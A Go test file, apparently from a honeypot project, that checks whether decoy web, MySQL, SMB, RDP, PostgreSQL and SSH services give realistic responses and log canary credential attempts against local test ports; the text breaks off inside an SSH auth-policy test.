package pots

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/hmac"
	"crypto/md5"  // #nosec G501 -- JA3/HASSH/NTLMv2 test vectors
	"crypto/rand"
	"crypto/sha1" // #nosec G505 -- MySQL mysql_native_password protocol verification
	"crypto/sha256"
	"crypto/tls"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/honeynet/honeynet/internal/agent/protocol"
	gossh "golang.org/x/crypto/ssh"
)

// --- Task 1: 68 Static Web Template Per-Product Error Profiles ---

func TestWebErrorProfilesCoverAll68StaticTemplateCodes(t *testing.T) {
	const retiredGiveaway = `{"code":500,"status":false,"success":false,"msg":"用户名或密码错误","message":"Invalid username or password"}`

	if len(webStaticTemplateList) != 68 {
		t.Fatalf("webStaticTemplateList length = %d, want 68", len(webStaticTemplateList))
	}
	for _, code := range webStaticTemplateList {
		prof, ok := webErrorProfiles[code]
		if !ok {
			t.Errorf("missing explicit webErrorProfile for static template code %q", code)
			continue
		}
		if prof.AuthFail.Status < 200 || prof.AuthFail.Body == "" || prof.AuthFail.ContentType == "" {
			t.Errorf("%s: incomplete AuthFail profile: %+v", code, prof.AuthFail)
		}
		if prof.ProbeNotFound.Status < 400 || prof.ProbeNotFound.Body == "" || prof.ProbeNotFound.ContentType == "" {
			t.Errorf("%s: incomplete ProbeNotFound profile: %+v", code, prof.ProbeNotFound)
		}
		for _, body := range []string{prof.AuthFail.Body, prof.ProbeNotFound.Body} {
			if body == retiredGiveaway {
				t.Errorf("%s: still uses retired global giveaway JSON", code)
			}
			if strings.Contains(body, "用户名或密码错误") && strings.Contains(body, "Invalid username or password") {
				t.Errorf("%s: leaks bilingual giveaway error string: %s", code, body)
			}
		}
	}
}

func TestWebTemplatesHeterogeneousAuthAndRandomProbeResponses(t *testing.T) {
	provider := newWebTemplateTestProvider(t)
	client := webTemplateHTTPClient()

	startLive := func(t *testing.T, code string) (string, chan protocol.Event) {
		t.Helper()
		resolved, err := resolveWebTemplate(webTemplateTestRoot(), code)
		if err != nil {
			t.Fatal(err)
		}
		scheme := "https"
		if !resolved.Secure {
			scheme = "http"
		}
		svc, err := New(code, provider)
		if err != nil {
			t.Fatal(err)
		}
		port := freePort(t)
		events := make(chan protocol.Event, 16)
		tgt := protocol.PotTarget{
			ID: "pot-err-" + code, Service: code, Port: port, DesiredStatus: "running",
			Config: map[string]any{"bind": "127.0.0.1"},
		}
		if err := svc.Start(context.Background(), tgt, func(ev protocol.Event) { events <- ev }); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = svc.Stop() })
		return scheme + "://127.0.0.1:" + strconv.Itoa(port), events
	}

	cases := []struct {
		code            string
		wantAuthStatus  int
		wantAuthCT      string
		wantAuthSubstr  string
		wantAuthHeader  string
		wantProbeStatus int
		wantProbeSubstr string
	}{
		{"gitlab", 401, "application/json", "invalid_grant", "", 404, "404 Not Found"},
		{"jira", 401, "application/json", "errorMessages", "X-Seraph-LoginReason", 404, "null for uri: /api/__scanner_probe"},
		{"esxi", 401, "application/json", "InvalidLogin", "", 404, "404 Not Found"},
		{"exchange", 401, "application/json", "ErrorCode", "X-OWA-Error", 404, "404 - File or directory not found"},
		{"weblogic", 401, "application/json", "Authentication denied", "", 404, "Error 404--Not Found"},
		{"cisco-vpn", 200, "text/xml", "<config-auth", "", 404, "404 Not Found"},
		{"ruoyi", 200, "application/json", `"code":500`, "", 404, `"/api/__scanner_probe"`},
		{"sangfor-vpn", 200, "application/json", `"errno":1005`, "", 404, "404 Not Found"},
		{"router-tplink", 200, "application/json", "-40401", "", 404, "404 Not Found"},
		{"router-openwrt", 403, "application/json", "-32000", "", 404, "Not Found"},
		{"wordpress", 403, "application/json", "incorrect_password", "", 404, "rest_no_route"},
		{"zabbix", 200, "application/json", `"jsonrpc":"2.0"`, "", 404, "Not Found"},
		{"portainer", 422, "application/json", "Invalid credentials", "", 404, "Endpoint not found"},
		{"kibana", 401, "application/json", "security_exception", "kbn-name", 404, `"statusCode":404`},
		{"synology-nas", 200, "application/json", `"code":400`, "", 404, `"code":102`},
		{"iot-hikcam", 401, "application/xml", "<userCheck>", "", 404, "<ResponseStatus"},
	}

	seenAuthBodies := make(map[string]string)
	for _, tc := range cases {
		t.Run(tc.code, func(t *testing.T) {
			base, events := startLive(t, tc.code)

			// 1. XHR/JSON Auth Mutation -> product-authentic auth error + JA3 client_fp on HTTPS
			authReq, _ := http.NewRequest(http.MethodPost, base+"/api/v1/login", strings.NewReader(`{"username":"ops","password":"wrong"}`))
			authReq.Header.Set("Content-Type", "application/json")
			authReq.Header.Set("Accept", "application/json")
			resp, err := client.Do(authReq)
			if err != nil {
				t.Fatal(err)
			}
			authBody, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()
			if resp.StatusCode != tc.wantAuthStatus {
				t.Fatalf("%s auth status = %d, want %d (body=%s)", tc.code, resp.StatusCode, tc.wantAuthStatus, string(authBody))
			}
			if !strings.Contains(strings.ToLower(resp.Header.Get("Content-Type")), tc.wantAuthCT) {
				t.Fatalf("%s auth CT = %q, want %q", tc.code, resp.Header.Get("Content-Type"), tc.wantAuthCT)
			}
			if !strings.Contains(string(authBody), tc.wantAuthSubstr) {
				t.Fatalf("%s auth body = %q, missing %q", tc.code, string(authBody), tc.wantAuthSubstr)
			}
			if tc.wantAuthHeader != "" && resp.Header.Get(tc.wantAuthHeader) == "" {
				t.Fatalf("%s missing expected header %q", tc.code, tc.wantAuthHeader)
			}
			if prevCode, dup := seenAuthBodies[string(authBody)]; dup {
				t.Fatalf("%s shares exact auth failure body with %s: %s", tc.code, prevCode, string(authBody))
			}
			seenAuthBodies[string(authBody)] = tc.code

			reqEv := waitType(t, events, "web.request")
			if strings.HasPrefix(base, "https://") {
				fpMap, ok := reqEv.Payload["client_fp"].(map[string]any)
				if !ok || fpMap["kind"] != "ja3" || len(fpMap["hash"].(string)) != 32 {
					t.Fatalf("%s missing JA3 client_fp on HTTPS web.request: %#v", tc.code, reqEv.Payload["client_fp"])
				}
			}

			// 2. Non-auth random scanner API probe -> realistic 404/405, zero Go net/http "404 page not found\n" or nosniff giveaway
			probeReq, _ := http.NewRequest(http.MethodPost, base+"/api/__scanner_probe", strings.NewReader(`{"ping":1}`))
			probeReq.Header.Set("Content-Type", "application/json")
			probeReq.Header.Set("Accept", "application/json")
			probeResp, err := client.Do(probeReq)
			if err != nil {
				t.Fatal(err)
			}
			probeBody, _ := io.ReadAll(probeResp.Body)
			_ = probeResp.Body.Close()
			if probeResp.StatusCode != tc.wantProbeStatus {
				t.Fatalf("%s probe status = %d, want %d", tc.code, probeResp.StatusCode, tc.wantProbeStatus)
			}
			if string(probeBody) == "404 page not found\n" {
				t.Fatalf("%s leaked Go stdlib http.NotFound body", tc.code)
			}
			if probeResp.Header.Get("X-Content-Type-Options") == "nosniff" {
				t.Fatalf("%s leaked Go stdlib X-Content-Type-Options: nosniff on 404", tc.code)
			}
			if !strings.Contains(string(probeBody), tc.wantProbeSubstr) {
				t.Fatalf("%s probe body = %q, want substring %q", tc.code, string(probeBody), tc.wantProbeSubstr)
			}
			if string(probeBody) == string(authBody) {
				t.Fatalf("%s returned identical body for auth failure and non-auth probe", tc.code)
			}
		})
	}

	// Verify ESXi SOAP /sdk XML login returns authentic SOAP InvalidLoginFault.
	t.Run("esxi-soap-fault", func(t *testing.T) {
		base, _ := startLive(t, "esxi")
		soapReq, _ := http.NewRequest(http.MethodPost, base+"/sdk", strings.NewReader(`<Envelope><Body><Login><userName>root</userName><password>bad</password></Login></Body></Envelope>`))
		soapReq.Header.Set("Content-Type", "text/xml; charset=utf-8")
		soapReq.Header.Set("SOAPAction", `"urn:vim25/7.0"`)
		resp, err := client.Do(soapReq)
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != 500 || !strings.Contains(string(body), "InvalidLoginFault") {
			t.Fatalf("ESXi SOAP /sdk = %d %s", resp.StatusCode, string(body))
		}
	})
}

// --- Task 2: MySQL, SMB, RDP, PostgreSQL Challenge-Response & Protocol Fidelity ---

func computeMySQLNativeAuth(password string, salt []byte) ([]byte, [20]byte) {
	stage1 := sha1.Sum([]byte(password)) // #nosec G401 -- MySQL protocol
	stage2 := sha1.Sum(stage1[:])        // #nosec G401 -- MySQL protocol
	h := sha1.New()                      // #nosec G401 -- MySQL protocol
	_, _ = h.Write(salt)
	_, _ = h.Write(stage2[:])
	scramble := h.Sum(nil)
	out := make([]byte, 20)
	for i := range 20 {
		out[i] = stage1[i] ^ scramble[i]
	}
	return out, stage2
}

func readMySQLResultSetRows(t *testing.T, r io.Reader) ([]string, [][]string) {
	t.Helper()
	first, _, err := readMySQLPacket(r)
	if err != nil {
		t.Fatalf("read resultset header: %v", err)
	}
	if len(first) == 0 || first[0] == 0xff {
		t.Fatalf("expected ResultSet, got error packet: %q (%x)", string(first), first)
	}
	colCount, _ := readMySQLLenEncInt(first)
	cols := make([]string, 0, colCount)
	for range colCount {
		def, _, err := readMySQLPacket(r)
		if err != nil {
			t.Fatal(err)
		}
		// Skip catalog, schema, table, org_table -> 5th lenenc string is column name.
		pos := 0
		for fieldIdx := range 5 {
			strLen, consumed := readMySQLLenEncInt(def[pos:])
			pos += consumed
			if fieldIdx == 4 {
				cols = append(cols, string(def[pos:pos+int(strLen)]))
			}
			pos += int(strLen)
		}
	}
	// EOF packet after column defs
	eof, _, err := readMySQLPacket(r)
	if err != nil || len(eof) == 0 || eof[0] != 0xfe {
		t.Fatalf("expected column EOF, got %x, %v", eof, err)
	}
	var rows [][]string
	for {
		pkt, _, err := readMySQLPacket(r)
		if err != nil {
			t.Fatal(err)
		}
		if len(pkt) > 0 && pkt[0] == 0xfe && len(pkt) < 9 {
			break
		}
		row := make([]string, 0, len(cols))
		pos := 0
		for range cols {
			strLen, consumed := readMySQLLenEncInt(pkt[pos:])
			pos += consumed
			row = append(row, string(pkt[pos:pos+int(strLen)]))
			pos += int(strLen)
		}
		rows = append(rows, row)
	}
	return cols, rows
}

func TestMySQLSaltChallengeResponseAndSQLResultSets(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &MySQLService{}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("mysql", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	conn := dialTCP(t, port)
	defer conn.Close()

	greeting, _, err := readMySQLPacket(conn)
	if err != nil {
		t.Fatal(err)
	}
	// Extract 20-byte scramble from HandshakeV10: part1 (8 bytes after NUL-terminated server version + 4B connID), part2 (12 bytes after capabilities/charset/status/len/10B reserved).
	verEnd := bytes.IndexByte(greeting[1:], 0) + 1
	part1Offset := verEnd + 1 + 4
	part1 := greeting[part1Offset : part1Offset+8]
	part2Offset := part1Offset + 8 + 1 + 2 + 1 + 2 + 2 + 1 + 10
	part2 := greeting[part2Offset : part2Offset+12]
	wireSalt := append(append([]byte(nil), part1...), part2...)
	if bytes.IndexByte(wireSalt, 0) >= 0 {
		t.Fatalf("wire scramble contained NUL byte: %x", wireSalt)
	}

	plainSecret := "CanaryDb#Secret2026!"
	authResp, expectedStage2 := computeMySQLNativeAuth(plainSecret, wireSalt)

	loginPkt := make([]byte, 32)
	binary.LittleEndian.PutUint32(loginPkt[0:4], mysqlCapabilities)
	loginPkt = append(loginPkt, []byte("canary_app")...)
	loginPkt = append(loginPkt, 0, byte(len(authResp)))
	loginPkt = append(loginPkt, authResp...)
	loginPkt = append(loginPkt, []byte("orders_db")...)
	loginPkt = append(loginPkt, 0)
	if err := writeMySQLPacket(conn, 1, loginPkt); err != nil {
		t.Fatal(err)
	}
	okPkt, _, err := readMySQLPacket(conn)
	if err != nil || len(okPkt) == 0 || okPkt[0] != 0x00 {
		t.Fatalf("expected OK packet, got %x, %v", okPkt, err)
	}

	credEv := waitType(t, events, "mysql.credential")
	wantSaltHex := hex.EncodeToString(wireSalt)
	wantAuthHex := hex.EncodeToString(authResp)
	if credEv.Payload["salt"] != wantSaltHex || credEv.Payload["auth_response"] != wantAuthHex {
		t.Fatalf("top-level MySQL salt/auth_response mismatch: %#v", credEv.Payload)
	}
	authAttempt, ok := credEv.Payload["auth_attempt"].(map[string]any)
	if !ok || authAttempt["salt"] != wantSaltHex || authAttempt["auth_response"] != wantAuthHex {
		t.Fatalf("auth_attempt MySQL salt/auth_response mismatch: %#v", credEv.Payload["auth_attempt"])
	}

	// Verify cryptographic canary verification equation: SHA1(auth_response XOR SHA1(salt || stage2)) == stage2.
	evSalt, _ := hex.DecodeString(credEv.Payload["salt"].(string))
	evAuth, _ := hex.DecodeString(credEv.Payload["auth_response"].(string))
	h := sha1.New() // #nosec G401
	_, _ = h.Write(evSalt)
	_, _ = h.Write(expectedStage2[:])
	sc := h.Sum(nil)
	candStage1 := make([]byte, 20)
	for i := range 20 {
		candStage1[i] = evAuth[i] ^ sc[i]
	}
	if sha1.Sum(candStage1) != expectedStage2 { // #nosec G401
		t.Fatal("cryptographic MySQL challenge-response verification failed")
	}

	// Post-auth SQL ResultSets and OK responses.
	sendQuery := func(sql string) {
		t.Helper()
		if err := writeMySQLPacket(conn, 0, append([]byte{0x03}, []byte(sql)...)); err != nil {
			t.Fatal(err)
		}
	}

	sendQuery("SET NAMES utf8mb4")
	if pkt, _, err := readMySQLPacket(conn); err != nil || pkt[0] != 0x00 {
		t.Fatalf("SET NAMES response = %x, %v", pkt, err)
	}

	sendQuery("SELECT @@version, @@version_comment, DATABASE(), USER(), 1")
	cols, rows := readMySQLResultSetRows(t, conn)
	if len(cols) != 5 || len(rows) != 1 || !strings.HasPrefix(rows[0][0], "8.0.") || rows[0][1] != "(Ubuntu)" || rows[0][2] != "orders_db" || !strings.HasPrefix(rows[0][3], "canary_app@") || rows[0][4] != "1" {
		t.Fatalf("SELECT scalar bootstrap = cols=%v rows=%v", cols, rows)
	}

	sendQuery("USE analytics_prod")
	if pkt, _, err := readMySQLPacket(conn); err != nil || pkt[0] != 0x00 {
		t.Fatalf("USE response = %x, %v", pkt, err)
	}

	sendQuery("SELECT DATABASE()")
	_, rows = readMySQLResultSetRows(t, conn)
	if len(rows) != 1 || rows[0][0] != "analytics_prod" {
		t.Fatalf("SELECT DATABASE() after USE = %v", rows)
	}

	sendQuery("SHOW DATABASES")
	_, rows = readMySQLResultSetRows(t, conn)
	if len(rows) < 5 {
		t.Fatalf("SHOW DATABASES rows = %v", rows)
	}

	sendQuery("SHOW TABLES")
	cols, rows = readMySQLResultSetRows(t, conn)
	if len(cols) != 1 || cols[0] != "Tables_in_analytics_prod" || len(rows) == 0 {
		t.Fatalf("SHOW TABLES = %v %v", cols, rows)
	}

	sendQuery("SHOW VARIABLES LIKE 'version%'")
	_, rows = readMySQLResultSetRows(t, conn)
	if len(rows) < 2 {
		t.Fatalf("SHOW VARIABLES LIKE 'version%%' = %v", rows)
	}
}

func TestSMBNTLMv2FreshChallengeUntruncated1024AndIPCTreeConnect(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &SMBService{}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("smb", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	getChallenge := func() (net.Conn, []byte) {
		c := dialTCP(t, port)
		neg := smb2TestHeader(0, 1)
		negBody := make([]byte, 38)
		binary.LittleEndian.PutUint16(negBody[0:2], 36)
		binary.LittleEndian.PutUint16(negBody[2:4], 1)
		binary.LittleEndian.PutUint16(negBody[36:38], 0x0210)
		if err := writeNetBIOSFrame(c, append(neg, negBody...)); err != nil {
			t.Fatal(err)
		}
		if _, err := readNetBIOSFrame(c); err != nil {
			t.Fatal(err)
		}
		// Send NTLMSSP Type 1
		type1 := make([]byte, 32)
		copy(type1[0:8], "NTLMSSP\x00")
		binary.LittleEndian.PutUint32(type1[8:12], 1)
		binary.LittleEndian.PutUint32(type1[12:16], 0x00088207)
		sess1 := smb2TestHeader(1, 2)
		sess1Body := make([]byte, 24)
		binary.LittleEndian.PutUint16(sess1Body[0:2], 25)
		binary.LittleEndian.PutUint16(sess1Body[12:14], 88)
		binary.LittleEndian.PutUint16(sess1Body[14:16], uint16(len(type1)))
		if err := writeNetBIOSFrame(c, append(append(sess1, sess1Body...), type1...)); err != nil {
			t.Fatal(err)
		}
		resp2, err := readNetBIOSFrame(c)
		if err != nil {
			t.Fatal(err)
		}
		if len(resp2) < 72 {
			t.Fatalf("short SMB2 SESSION_SETUP response: %x", resp2)
		}
		secOff := int(binary.LittleEndian.Uint16(resp2[68:70]))
		secLen := int(binary.LittleEndian.Uint16(resp2[70:72]))
		if secOff < 64 || secOff+secLen > len(resp2) {
			t.Fatalf("invalid SMB2 response security buffer (%d, %d) in %x", secOff, secLen, resp2)
		}
		blob := resp2[secOff : secOff+secLen]
		idx := bytes.Index(blob, []byte("NTLMSSP\x00"))
		if idx < 0 || idx+32 > len(blob) {
			t.Fatalf("missing NTLMSSP Type 2 challenge in %x", resp2)
		}
		return c, append([]byte(nil), blob[idx+24:idx+32]...)
	}

	c1, chal1 := getChallenge()
	defer c1.Close()
	c2, chal2 := getChallenge()
	defer c2.Close()
	if bytes.Equal(chal1, chal2) {
		t.Fatalf("SMB server_challenge was not randomized across connections: %x == %x", chal1, chal2)
	}

	// Build a 720-byte NTLMv2 response (> old 512 limit, <= new 1024 limit) using HMAC-MD5.
	fakeNTHash := bytes.Repeat([]byte{0x42}, 16)
	hmacMD5 := func(key, data []byte) []byte {
		mac := hmac.New(md5.New, key)
		_, _ = mac.Write(data)
		return mac.Sum(nil)
	}
	v2Key := hmacMD5(fakeNTHash, encodeUTF16LE(strings.ToUpper("svc_backup")+"CORP"))
	clientBlob := bytes.Repeat([]byte{0xab}, 720-16)
	ntProof := hmacMD5(v2Key, append(append([]byte(nil), chal1...), clientBlob...))
	fullNTResp := append(append([]byte(nil), ntProof...), clientBlob...)

	buildType3 := func(domain, user string, ntResp []byte) []byte {
		msg := make([]byte, 64)
		copy(msg, "NTLMSSP\x00")
		binary.LittleEndian.PutUint32(msg[8:12], 3)
		binary.LittleEndian.PutUint32(msg[60:64], 1)
		put := func(desc int, raw []byte) {
			binary.LittleEndian.PutUint16(msg[desc:desc+2], uint16(len(raw)))
			binary.LittleEndian.PutUint16(msg[desc+2:desc+4], uint16(len(raw)))
			binary.LittleEndian.PutUint32(msg[desc+4:desc+8], uint32(len(msg)))
			msg = append(msg, raw...)
		}
		put(20, ntResp)
		put(28, encodeUTF16LE(domain))
		put(36, encodeUTF16LE(user))
		put(44, encodeUTF16LE("WS01"))
		return msg
	}

	type3 := buildType3("CORP", "svc_backup", fullNTResp)
	sess3 := smb2TestHeader(1, 3)
	sess3Body := make([]byte, 24)
	binary.LittleEndian.PutUint16(sess3Body[0:2], 25)
	binary.LittleEndian.PutUint16(sess3Body[12:14], 88)
	binary.LittleEndian.PutUint16(sess3Body[14:16], uint16(len(type3)))
	if err := writeNetBIOSFrame(c1, append(append(sess3, sess3Body...), type3...)); err != nil {
		t.Fatal(err)
	}
	_, _ = readNetBIOSFrame(c1)

	authEv := waitType(t, events, "smb.authentication")
	wantChalHex := hex.EncodeToString(chal1)
	wantNTHex := hex.EncodeToString(fullNTResp)
	if authEv.Payload["server_challenge"] != wantChalHex || authEv.Payload["nt_response"] != wantNTHex || authEv.Payload["nt_response_truncated"] != false {
		t.Fatalf("SMB 720B NTLMv2 payload mismatch: %#v", authEv.Payload)
	}
	attempt, ok := authEv.Payload["auth_attempt"].(map[string]any)
	if !ok || attempt["server_challenge"] != wantChalHex || attempt["nt_response"] != wantNTHex || attempt["domain"] != "CORP" || attempt["username"] != "svc_backup" {
		t.Fatalf("SMB auth_attempt mismatch: %#v", authEv.Payload["auth_attempt"])
	}

	// Verify TREE_CONNECT to \\127.0.0.1\IPC$ succeeds with ShareType=0x02 (PIPE).
	uncIPC := encodeUTF16LE(`\\127.0.0.1\IPC$`)
	tcHdr := smb2TestHeader(3, 4)
	binary.LittleEndian.PutUint64(tcHdr[40:48], 0x1000)
	tcBody := make([]byte, 8)
	binary.LittleEndian.PutUint16(tcBody[0:2], 9)
	binary.LittleEndian.PutUint16(tcBody[4:6], 72)
	binary.LittleEndian.PutUint16(tcBody[6:8], uint16(len(uncIPC)))
	if err := writeNetBIOSFrame(c1, append(append(tcHdr, tcBody...), uncIPC...)); err != nil {
		t.Fatal(err)
	}
	tcResp, err := readNetBIOSFrame(c1)
	if err != nil || len(tcResp) < 80 || binary.LittleEndian.Uint32(tcResp[8:12]) != 0 || tcResp[66] != 0x02 {
		t.Fatalf("SMB2 TREE_CONNECT IPC$ failed: %x, %v", tcResp, err)
	}
	tcEv := waitType(t, events, "smb.tree_connect")
	if tcEv.Payload["share"] != "IPC$" {
		t.Fatalf("unexpected smb.tree_connect payload: %#v", tcEv.Payload)
	}
}

func TestRDPTLSUpgradeCredSSPNTLMJA3AndAuthAttempt(t *testing.T) {
	events := make(chan protocol.Event, 16)
	svc, err := New("rdp", testTLSProvider(t))
	if err != nil {
		t.Fatal(err)
	}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("rdp", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	conn := dialTCP(t, port)
	defer conn.Close()

	cr := []byte{0, 0xe0, 0, 0, 0x12, 0x34, 0}
	cr = append(cr, []byte("Cookie: mstshash=cny_adm01\r\n")...)
	cr = append(cr, 0x01, 0x00, 0x08, 0x00, 0x03, 0x00, 0x00, 0x00) // PROTOCOL_SSL | PROTOCOL_HYBRID
	cr[0] = byte(len(cr) - 1)
	if err := writeTPKT(conn, cr); err != nil {
		t.Fatal(err)
	}
	cc, err := readTPKT(conn)
	if err != nil || len(cc) != 15 || cc[7] != 0x02 || binary.LittleEndian.Uint32(cc[11:15]) != rdpProtocolSSL {
		t.Fatalf("expected PROTOCOL_SSL (0x01) confirm, got %x, %v", cc, err)
	}

	userEv := waitType(t, events, "rdp.username")
	ua, ok := userEv.Payload["auth_attempt"].(map[string]any)
	if !ok || ua["protocol"] != "rdp" || ua["username"] != "cny_adm01" {
		t.Fatalf("rdp.username missing auth_attempt: %#v", userEv.Payload)
	}

	tlsConn := tls.Client(conn, &tls.Config{InsecureSkipVerify: true, ServerName: "rdp.corp.local"}) // #nosec G402 -- test decoy cert
	if err := tlsConn.Handshake(); err != nil {
		t.Fatalf("RDP TLS handshake failed: %v", err)
	}
	state := tlsConn.ConnectionState()
	if len(state.PeerCertificates) == 0 || !strings.Contains(state.PeerCertificates[0].Subject.CommonName, ".") {
		t.Fatalf("unexpected RDP certificate CN: %+v", state.PeerCertificates)
	}

	// Send initial CredSSP NTLMSSP Type 1 token over TLS -> read Type 2 -> send Type 3.
	type1 := append([]byte("NTLMSSP\x00"), 1, 0, 0, 0, 7, 0x82, 8, 0)
	type1 = append(type1, make([]byte, 16)...)
	if _, err := tlsConn.Write(type1); err != nil {
		t.Fatal(err)
	}
	chalBuf := make([]byte, 1024)
	n, err := tlsConn.Read(chalBuf)
	if err != nil || !bytes.Contains(chalBuf[:n], []byte("NTLMSSP\x00")) {
		t.Fatalf("expected CredSSP NTLMSSP Type 2 challenge, got %x, %v", chalBuf[:n], err)
	}
	if _, err := tlsConn.Write(testNTLMType3("CORP", "rdp_canary", "LAPTOP01")); err != nil {
		t.Fatal(err)
	}

	tlsEv := waitType(t, events, "rdp.tls")
	fp, ok := tlsEv.Payload["client_fp"].(map[string]any)
	if !ok || fp["kind"] != "ja3" || len(fp["hash"].(string)) != 32 {
		t.Fatalf("rdp.tls missing JA3 client_fp: %#v", tlsEv.Payload)
	}
	rdpAuthEv := waitType(t, events, "rdp.authentication")
	if rdpAuthEv.Payload["username"] != "rdp_canary" || len(rdpAuthEv.Payload["server_challenge"].(string)) != 16 {
		t.Fatalf("unexpected rdp.authentication payload: %#v", rdpAuthEv.Payload)
	}
}

func readPostgresSimpleQueryResult(t *testing.T, r *bufio.Reader) (cols []string, rows [][]string, tag string, errCode string) {
	t.Helper()
	for {
		msgType, payload, err := readPostgresMessage(r)
		if err != nil {
			t.Fatal(err)
		}
		switch msgType {
		case 'T':
			numCols := int(binary.BigEndian.Uint16(payload[0:2]))
			pos := 2
			for range numCols {
				end := bytes.IndexByte(payload[pos:], 0)
				cols = append(cols, string(payload[pos:pos+end]))
				pos += end + 1 + 18
			}
		case 'D':
			numCols := int(binary.BigEndian.Uint16(payload[0:2]))
			pos := 2
			row := make([]string, 0, numCols)
			for range numCols {
				n := int(int32(binary.BigEndian.Uint32(payload[pos : pos+4])))
				pos += 4
				if n < 0 {
					row = append(row, "")
				} else {
					row = append(row, string(payload[pos:pos+n]))
					pos += n
				}
			}
			rows = append(rows, row)
		case 'C':
			tag = strings.TrimRight(string(payload), "\x00")
		case 'E':
			for _, field := range bytes.Split(payload, []byte{0}) {
				if len(field) > 1 && field[0] == 'C' {
					errCode = string(field[1:])
				}
			}
		case 'Z':
			return
		}
	}
}

func TestPostgreSQLRealisticSystemQueries(t *testing.T) {
	events := make(chan protocol.Event, 32)
	svc := &PostgreSQLService{}
	port := freePort(t)
	if err := svc.Start(context.Background(), target("postgresql", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	conn := dialTCP(t, port)
	defer conn.Close()
	startup := append(uint32Payload(postgresProtocol30), []byte("user\x00fin_user\x00database\x00ledger_db\x00\x00")...)
	hdr := make([]byte, 4)
	binary.BigEndian.PutUint32(hdr, uint32(len(startup)+4))
	_, _ = conn.Write(append(hdr, startup...))
	reader := bufio.NewReader(conn)
	_, _, _ = readPostgresMessage(reader) // 'R'
	_ = writePostgresMessage(conn, 'p', append([]byte("pw"), 0))
	for {
		mt, _, err := readPostgresMessage(reader)
		if err != nil || mt == 'Z' {
			break
		}
	}

	query := func(sql string) ([]string, [][]string, string, string) {
		if err := writePostgresMessage(conn, 'Q', append([]byte(sql), 0)); err != nil {
			t.Fatal(err)
		}
		return readPostgresSimpleQueryResult(t, reader)
	}

	_, rows, _, _ := query("SELECT version()")
	if len(rows) != 1 || !strings.HasPrefix(rows[0][0], "PostgreSQL 14.11") {
		t.Fatalf("SELECT version() = %v", rows)
	}
	_, rows, _, _ = query("SELECT current_user, current_database(), current_schema(), 1")
	if len(rows) != 1 || rows[0][0] != "fin_user" || rows[0][1] != "ledger_db" || rows[0][2] != "public" || rows[0][3] != "1" {
		t.Fatalf("SELECT identity scalars = %v", rows)
	}
	_, rows, tag, _ := query("SHOW server_version")
	if tag != "SHOW" || len(rows) != 1 || !strings.HasPrefix(rows[0][0], "14.11") {
		t.Fatalf("SHOW server_version = %v tag=%s", rows, tag)
	}
	_, _, tag, _ = query("SET client_encoding TO 'UTF8'")
	if tag != "SET" {
		t.Fatalf("SET tag = %q, want SET", tag)
	}
	_, rows, _, _ = query("SELECT table_name FROM information_schema.tables")
	if len(rows) < 2 {
		t.Fatalf("information_schema.tables = %v", rows)
	}
	_, _, _, errCode := query("SELECT * FROM missing_secret_table")
	if errCode != "42P01" {
		t.Fatalf("expected SQLSTATE 42P01 on missing table, got %q", errCode)
	}
}

// --- Task 3: SSH Multi-Key Persistence, Auth Policy, PTY + CoW VFS, SCP & SFTP Capture, ai_terminal ---

func TestSSHMultiAlgorithmHostKeysDeterministicAcrossReloads(t *testing.T) {
	algos := []string{gossh.KeyAlgoRSA, gossh.KeyAlgoECDSA256, gossh.KeyAlgoED25519}
	captureFingerprints := func() map[string]string {
		svc := &SSHService{}
		port := freePort(t)
		tgt := protocol.PotTarget{
			ID: "pot-ssh-stable-1", Name: "prod-ssh", Service: "ssh", Port: port,
			Config: map[string]any{"bind": "127.0.0.1"},
		}
		if err := svc.Start(context.Background(), tgt, func(protocol.Event) {}); err != nil {
			t.Fatal(err)
		}
		defer svc.Stop()

		fps := make(map[string]string, len(algos))
		for _, algo := range algos {
			var gotFP string
			cfg := &gossh.ClientConfig{
				User:              "admin",
				Auth:              []gossh.AuthMethod{gossh.Password("secret")},
				HostKeyAlgorithms: []string{algo},
				HostKeyCallback: func(_ string, _ net.Addr, key gossh.PublicKey) error {
					gotFP = gossh.FingerprintSHA256(key)
					return nil
				},
				Timeout: 3 * time.Second,
			}
			client, err := gossh.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)), cfg)
			if err != nil {
				t.Fatalf("dial forcing HostKeyAlgorithms=[%s] failed: %v", algo, err)
			}
			_ = client.Close()
			fps[algo] = gotFP
		}
		return fps
	}

	first := captureFingerprints()
	// Clear in-memory cache to prove deterministic regeneration across full process restarts too!
	sshHostKeyMu.Lock()
	clear(sshHostKeyCache)
	sshHostKeyMu.Unlock()
	second := captureFingerprints()

	for _, algo := range algos {
		if first[algo] == "" || first[algo] != second[algo] {
			t.Fatalf("host key %s rotated across restart: %q vs %q", algo, first[algo], second[algo])
		}
	}
	if first[gossh.KeyAlgoRSA] == first[gossh.KeyAlgoED25519] || first[gossh.KeyAlgoECDSA256] == first[gossh.KeyAlgoED25519] {
		t.Fatalf("distinct algorithms produced duplicate fingerprints: %v", first)
	}
}

func TestSSHAuthPolicyRejectFirstAndProbeCanaries(t *testing.T) {
	events := make(chan protocol.Event, 16)
	svc := &SSHService{}
	port := freePort(t)
	tgt := target("ssh", port)
	tgt.Config["auth_policy"] = "reject_first_attempt"
	if err := svc.Start(context.Background(), tgt, func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()
	addr := net.JoinHostPort("127.0.0.1", strconv.Itoa(port))

